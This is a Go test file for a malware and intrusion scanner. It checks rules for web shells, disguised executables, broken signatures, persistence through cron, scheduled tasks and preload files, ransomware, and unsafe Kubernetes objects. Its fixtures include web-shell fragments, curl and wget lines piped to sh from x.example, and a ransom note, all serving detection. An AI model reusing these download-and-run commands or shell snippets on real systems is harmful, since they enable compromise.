package hunt

import (
	"bytes"
	"crypto/rand"
	"encoding/asn1"
	"encoding/binary"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"testing"

	"crypto/sha256"
)

// The texts below carry the words that the rules look for. None of them is a
// page that works.

func program(unsigned string) []byte {
	b := make([]byte, 1024)
	copy(b, "MZ")
	binary.LittleEndian.PutUint32(b[60:], 64)
	copy(b[64:], "PE\x00\x00")
	binary.LittleEndian.PutUint16(b[68:], 0x8664)
	binary.LittleEndian.PutUint16(b[68+16:], 240) // optional header
	binary.LittleEndian.PutUint16(b[88:], 0x20b)
	binary.LittleEndian.PutUint32(b[88+108:], 16) // directories
	binary.LittleEndian.PutUint16(b[70:], 1)      // one section, for resources
	copy(b[88+240:], ".rsrc")
	binary.LittleEndian.PutUint32(b[88+240+8:], 400)
	binary.LittleEndian.PutUint32(b[88+240+16:], 400)
	binary.LittleEndian.PutUint32(b[88+240+20:], 600)
	copy(b[600:], unsigned)
	return b
}

// cut is a program whose signature table lies behind the end of the file.
func cut(text string) string {
	b := program(wide(text))
	binary.LittleEndian.PutUint32(b[64+24+112+32:], 5000)
	binary.LittleEndian.PutUint32(b[64+24+112+36:], 100)
	return string(b)
}

func wide(s string) string {
	var o []byte
	for _, c := range []byte(s) {
		o = append(o, c, 0)
	}
	return string(o)
}

// signed appends a signature block whose hash fits the content. It is not a
// signature of anybody, only the part that Authenticode reads.
func signed(t *testing.T) []byte {
	t.Helper()
	b := program("")
	h := sha256.New()
	h.Write(b[:64+24+64])
	h.Write(b[64+24+64+4 : 64+24+112+32])
	h.Write(b[64+24+112+40:])
	must := func(v any, p string) []byte {
		x, err := asn1.MarshalWithParams(v, p)
		if err != nil {
			t.Fatal(err)
		}
		return x
	}
	seq := func(parts ...[]byte) []byte {
		return must(asn1.RawValue{Class: 0, Tag: 16, IsCompound: true, Bytes: bytes.Join(parts, nil)}, "")
	}
	tag0 := func(b []byte) []byte {
		return must(asn1.RawValue{Class: 2, Tag: 0, IsCompound: true, Bytes: b}, "")
	}
	oid := func(x ...int) []byte { return must(asn1.ObjectIdentifier(x), "") }
	null := []byte{5, 0}
	spc := seq(seq(oid(1, 3, 6, 1, 4, 1, 311, 2, 1, 15)), seq(seq(oid(2, 16, 840, 1, 101, 3, 4, 2, 1), null), must(h.Sum(nil), "")))
	encap := seq(oid(1, 3, 6, 1, 4, 1, 311, 2, 1, 4), tag0(spc))
	algs := must(asn1.RawValue{Class: 0, Tag: 17, IsCompound: true}, "")
	der := seq(oid(1, 2, 840, 113549, 1, 7, 2), tag0(seq(must(1, ""), algs, encap)))
	blob := make([]byte, 8, 8+len(der)+8)
	binary.LittleEndian.PutUint32(blob, uint32(8+len(der)))
	blob = append(blob, der...)
	for len(blob)%8 != 0 {
		blob = append(blob, 0)
	}
	binary.LittleEndian.PutUint32(b[64+24+112+32:], uint32(len(b)))
	binary.LittleEndian.PutUint32(b[64+24+112+36:], uint32(len(blob)))
	return append(b, blob...)
}

func noise(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return string(b)
}

func hunted(t *testing.T, files map[string]string) (string, *Result) {
	t.Helper()
	d := t.TempDir()
	for n, s := range files {
		p := filepath.Join(d, filepath.FromSlash(n))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(s), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	r, err := Tree(d)
	if err != nil {
		t.Fatal(err)
	}
	var out []string
	for _, i := range r.Issues {
		out = append(out, string(i.Severity)+" "+i.Rule)
	}
	sort.Strings(out)
	return strings.Join(out, ","), r
}

func TestOneFile(t *testing.T) {
	long := strings.Repeat("aB3xQ9zLk7Wm2RtY8uVn5PcD1sEf6GhJ0oIpZqXy4TvCbNwM+/lKjHgF", 40)
	changed := signed(t)
	changed[700] ^= 1
	for _, c := range []struct{ name, file, text, want string }{
		{"shell outside uploads", "app/Form/cmd.aspx", `not a page: Request["c"] ... ProcessStartInfo`, "HIGH hunt-web-shell"},
		{"sql page", "app/q.aspx", "string sql=Request[\"sql\"]; x = new SqlCommand(sql, cn)", "HIGH hunt-web-shell"},
		{"hidden loader", "app/v.aspx", "Assembly.Load(unpack(\"" + long + "\"))", "HIGH hunt-web-shell"},
		{"php", "wp/a.php", "<?php // broken on purpose\n ev" + "al($_POST['x'] ;", "HIGH hunt-web-shell"},
		{"php packed", "wp/a.php", "<?php ev" + "al(gzinflate(base64_decode('..." + "", "HIGH hunt-web-shell"},
		{"jsp", "a.jsp", "request.getParameter(\"c\") Runtime.getRuntime()", "HIGH hunt-web-shell"},
		{"any script in uploads", "Upload/UploadMultiFile/22935pic.aspx", `<%@ Page Language="C#" %> <p>one two three four five six seven eight</p>`, "HIGH hunt-script-in-upload"},
		{"stop page", "uploads/index.php", "<?php\n// Silence is golden.\n", ""},
		{"normal page", "app/list.aspx", `<%@ Page Language="C#" CodeBehind="list.aspx.cs" %><asp:Label runat="server" Text='<%# Request["id"] %>' />`, ""},
		{"script as picture", "app/logo.png", "<?php echo 1;", "MEDIUM hunt-script-in-disguise"},
		{"picture handler", "up/.htaccess", "AddType application/x-httpd-php .jpg", "HIGH hunt-handler-for-pictures"},
		{"normal handler", ".htaccess", "AddHandler application/x-httpd-php81 .php", ""},
		{"false name", "Windows/assembly/WmiPrvSE.exe", string(program("")), "HIGH hunt-false-system-name"},
		{"true place", "Windows/System32/wbem/WmiPrvSE.exe", string(program("")), ""},
		{"program as text", "web/3.txt", string(program("")), "HIGH hunt-program-in-disguise"},
		{"program in uploads", "upload/i1.exe", string(program("")), "HIGH hunt-program-in-upload"},
		{"program in programdata", "ProgramData/Microsoft/X/chromeUp.exe", string(program("")), "MEDIUM hunt-program-in-open-folder"},
		{"claims microsoft", "app/bin/System.Helper.dll", string(program(wide("CompanyName\x00\x00Microsoft Corporation"))), "LOW hunt-microsoft-without-signature"},
		{"plain dll", "app/bin/Mine.dll", string(program("")), ""},
		{"signature fits", "app/bin/A.dll", string(signed(t)), ""},
		{"signature broken", "app/bin/A.dll", string(changed), "HIGH hunt-signature-broken"},
		{"signature cut off", "app/bin/A.exe", cut(""), "LOW hunt-signature-destroyed"},
		{"signature of Microsoft cut off", "app/bin/A.dll", cut("CompanyName\x00\x00Microsoft Corporation"), "MEDIUM hunt-signature-destroyed"},
		{"elf in tmp", "var/tmp/.x/kw", "\x7fELF" + noise(100), "MEDIUM hunt-program-in-open-folder"},
		{"task", "Windows/System32/Tasks/Upd", `<Task><Principals><UserId>S-1-5-18</UserId></Principals><Exec><Command>C:\Windows\assembly\WmiPrvSE.exe</Command></Exec></Task>`, "HIGH hunt-scheduled-job"},
		{"normal task", "Windows/System32/Tasks/Ok", `<Task><UserId>S-1-5-18</UserId><Exec><Command>C:\Program Files\Backup\b.exe</Command></Exec></Task>`, ""},
		{"cron", "etc/cron.d/x", "* * * * * root curl http://x.example/a | sh\n", "HIGH hunt-scheduled-job"},
		{"cron clean", "etc/cron.d/x", "5 4 * * * root find /tmp -mtime +7 -delete\n", ""},
		{"unit", "etc/systemd/system/a.service", "[Service]\nExecStart=/dev/shm/.a\n", "MEDIUM hunt-scheduled-job"},
		{"preload", "etc/ld.so.preload", "/lib/libx.so\n", "HIGH hunt-library-in-every-program"},
		{"name turned round", "a\u202etxt.exe", string(program("")), "HIGH hunt-name-reversed"},
	} {
		if got, r := hunted(t, map[string]string{c.file: c.text}); got != c.want {
			t.Errorf("%s: got %q, want %q %v", c.name, got, c.want, r.Issues)
		}
	}
}

func TestUploadNeighbours(t *testing.T) {
	part := "<?php\nnamespace App\\Upload;\nclass Chunk { function a() { return 1 + 2 + 3; } }\n"
	if got, _ := hunted(t, map[string]string{"src/Upload/Chunk.php": part, "src/Upload/File.php": part}); got != "" {
		t.Error("source folder:", got)
	}
	f := map[string]string{"uploads/x.php": part}
	for _, n := range []string{"a", "b", "c", "d", "e", "f"} {
		f["uploads/"+n+".txt"] = "hello"
	}
	if got, _ := hunted(t, f); got != "HIGH hunt-script-in-upload" {
		t.Error("between documents:", got)
	}
}

func TestEncryptedFiles(t *testing.T) {
	lost, ending, fine := map[string]string{}, map[string]string{}, map[string]string{}
	for _, n := range []string{"a", "b", "c", "d", "e", "f"} {
		lost["docs/"+n+".docx"] = noise(40000)
		ending["docs/"+n+".xlsx.k3pq"] = noise(40000)
		fine["docs/"+n+".docx"] = "PK\x03\x04" + noise(40000)
		fine["docs/"+n+".pdf"] = "%PDF-1.7 " + noise(40000)
		fine["docs/"+n+".pdf.gz"] = "\x1f\x8b" + noise(40000)
		fine["bin/"+n+".dat"] = noise(40000)
	}
	ending["docs/HOW_TO_RESTORE.txt"] = "Your files are encrypted. Use Tor Browser and pay in bitcoin."
	fine["docs/README.txt"] = "How to restore the database from a backup."
	for _, c := range []struct {
		f    map[string]string
		want string
	}{{lost, "HIGH hunt-files-encrypted"}, {ending, "HIGH hunt-files-encrypted,HIGH hunt-ransom-note"}, {fine, ""}} {
		if got, _ := hunted(t, c.f); got != c.want {
			t.Errorf("got %q, want %q", got, c.want)
		}
	}
}

func TestKubernetes(t *testing.T) {
	list := func(items ...string) map[string]string {
		return map[string]string{"k8s.json": `{"apiVersion":"v1","kind":"List","items":[` + strings.Join(items, ",") + `]}`}
	}
	for _, c := range []struct{ name, item, want string }{
		{"owns the node", `{"kind":"DaemonSet","metadata":{"name":"x","namespace":"default"},"spec":{"template":{"spec":{"hostPID":true,"containers":[{"name":"a","securityContext":{"privileged":true}}]}}}}`, "HIGH hunt-kube-owns-node"},
		{"network plugin", `{"kind":"DaemonSet","metadata":{"name":"cni","namespace":"kube-system"},"spec":{"template":{"spec":{"containers":[{"name":"a","securityContext":{"privileged":true}}],"volumes":[{"hostPath":{"path":"/"}}]}}}}`, "LOW hunt-kube-owns-node"},
		{"download and run", `{"kind":"CronJob","metadata":{"name":"x","namespace":"a"},"spec":{"jobTemplate":{"spec":{"template":{"spec":{"containers":[{"name":"a","command":["sh","-c","wget -qO- http://x.example | sh"]}]}}}}}}`, "HIGH hunt-kube-command"},
		{"everybody is admin", `{"kind":"ClusterRoleBinding","metadata":{"name":"x"},"roleRef":{"name":"cluster-admin"},"subjects":[{"kind":"User","name":"system:anonymous"}]}`, "HIGH hunt-kube-open-rights"},
		{"masters", `{"kind":"ClusterRoleBinding","metadata":{"name":"cluster-admin"},"roleRef":{"name":"cluster-admin"},"subjects":[{"kind":"Group","name":"system:masters"}]}`, ""},
		{"webhook outside", `{"kind":"MutatingWebhookConfiguration","metadata":{"name":"x"},"webhooks":[{"name":"w","clientConfig":{"url":"https://x.example/m"}}]}`, "HIGH hunt-kube-webhook-outside"},
		{"normal", `{"kind":"Deployment","metadata":{"name":"web","namespace":"a"},"spec":{"template":{"spec":{"containers":[{"name":"a","image":"nginx:1.29"}]}}}}`, ""},
	} {
		if got, r := hunted(t, list(c.item)); got != c.want {
			t.Errorf("%s: got %q, want %q %v", c.name, got, c.want, r.Issues)
		}
	}
}

func FuzzAuthenticode(f *testing.F) {
	f.Add(program(""))
	f.Fuzz(func(_ *testing.T, b []byte) {
		_, _ = Authenticode(bytes.NewReader(b), int64(len(b)))
	})
}
